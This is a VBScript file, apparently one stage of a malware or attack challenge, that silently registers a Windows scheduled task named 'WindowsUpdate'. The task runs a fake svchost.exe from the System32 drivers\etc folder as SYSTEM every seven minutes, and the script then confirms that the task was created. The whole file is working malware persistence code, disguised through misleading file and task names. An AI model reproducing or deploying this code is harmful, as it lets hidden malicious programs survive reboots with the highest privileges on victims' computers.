' ScheduledTask.vbs
' Stage: persist via Scheduled Task - runs immediately, then every 7
'        minutes, 24/7, as SYSTEM (Challenge 9, unchanged).
Option Explicit

' ----- Configuration -----
Const DEST_FOLDER = "C:\Windows\System32\drivers\etc\"
Const DEST_FILE = "svchost.exe"
Const TASK_NAME = "WindowsUpdate"

Dim objShell, strFullPath, strSchTasks, strCommand
Set objShell = CreateObject("WScript.Shell")

strFullPath = DEST_FOLDER & DEST_FILE

strSchTasks = """%SystemRoot%\system32\schtasks.exe"""

strCommand = " /create /tn """ & TASK_NAME & """ /tr """ & strFullPath & """ " & _
             "/sc minute /mo 7 /ru SYSTEM /f"

' Create the task silently (wait for completion)
objShell.Run strSchTasks & strCommand, 0, True

' Verification
If objShell.Run(strSchTasks & " /query /tn """ & TASK_NAME & """", 0, True) <> 0 Then
    WScript.Echo "[!] Scheduled task creation failed."
    WScript.Quit(3)
End If
